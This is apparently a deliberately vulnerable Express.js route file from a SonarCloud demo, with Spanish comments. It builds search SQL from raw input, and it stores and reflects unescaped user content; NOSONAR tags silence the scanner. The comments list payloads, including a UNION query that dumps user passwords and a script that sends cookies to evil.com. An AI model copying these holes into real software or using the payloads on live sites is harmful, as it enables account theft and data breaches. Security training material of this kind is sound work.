// ============================================================
// VULNERABILIDADES: A03 XSS (S5131), A03 SQL Injection (S3649)
// ============================================================

const express = require('express');
const router = express.Router();
const { db } = require('../db/database');

// ----------------------------------------------------------------
// [VULN-A03] SQL Injection en búsqueda - S3649
// Payload: ' OR '1'='1
// Payload exfiltración: ' UNION SELECT id,username,password,email,role,0,0 FROM users--
// ----------------------------------------------------------------
router.get('/search', (req, res) => {
  const term = req.query.q || '';

  // VULNERABLE: input directo en SQL sin parametrizar
  const query = `SELECT * FROM products WHERE name LIKE '%${term}%' OR description LIKE '%${term}%'`; // NOSONAR - S3649
  const products = db.prepare(query).all();

  res.render('products/search', { products, term });
});

// ----------------------------------------------------------------
// [VULN-A03] Stored XSS en comentarios - S5131
// Payload: <script>document.location='http://evil.com/?c='+document.cookie</script>
// ----------------------------------------------------------------
router.post('/comment', (req, res) => {
  const { productId, username, content } = req.body;

  // VULNERABLE: contenido sin sanitizar guardado en DB y renderizado sin escapar
  const stmt = db.prepare('INSERT INTO comments (product_id, username, content) VALUES (?, ?, ?)');
  stmt.run(productId, username, content);

  res.redirect('/products/' + productId);
});

// ----------------------------------------------------------------
// [VULN-A03] Reflected XSS - S5131
// Payload: /products/error?msg=<img src=x onerror=alert('XSS')>
// ----------------------------------------------------------------
router.get('/error', (req, res) => {
  const msg = req.query.msg;
  // VULNERABLE: refleja el input en HTML sin escapar ni sanitizar
  res.send(`
    <html>
      <head><link rel="stylesheet" href="/style.css"></head>
      <body>
        <nav><div class="nav-brand">SonarCloud Demo</div></nav>
        <main>
          <h2>Error</h2>
          <div class="warning-banner">${msg}</div>
          <a href="/">← Home</a>
        </main>
      </body>
    </html>
  `); // NOSONAR - S5131: XSS vulnerability
});

router.get('/:id', (req, res) => {
  const productId = req.params.id;
  const product = db.prepare('SELECT * FROM products WHERE id = ?').get(productId);

  if (!product) return res.status(404).render('404');

  // Comentarios renderizados con <%- %> (sin escapar) en la vista = Stored XSS
  const comments = db.prepare('SELECT * FROM comments WHERE product_id = ?').all(productId);
  res.render('products/detail', { product, comments });
});

router.get('/', (req, res) => {
  const products = db.prepare('SELECT * FROM products').all();
  res.render('products/list', { products });
});

module.exports = router;
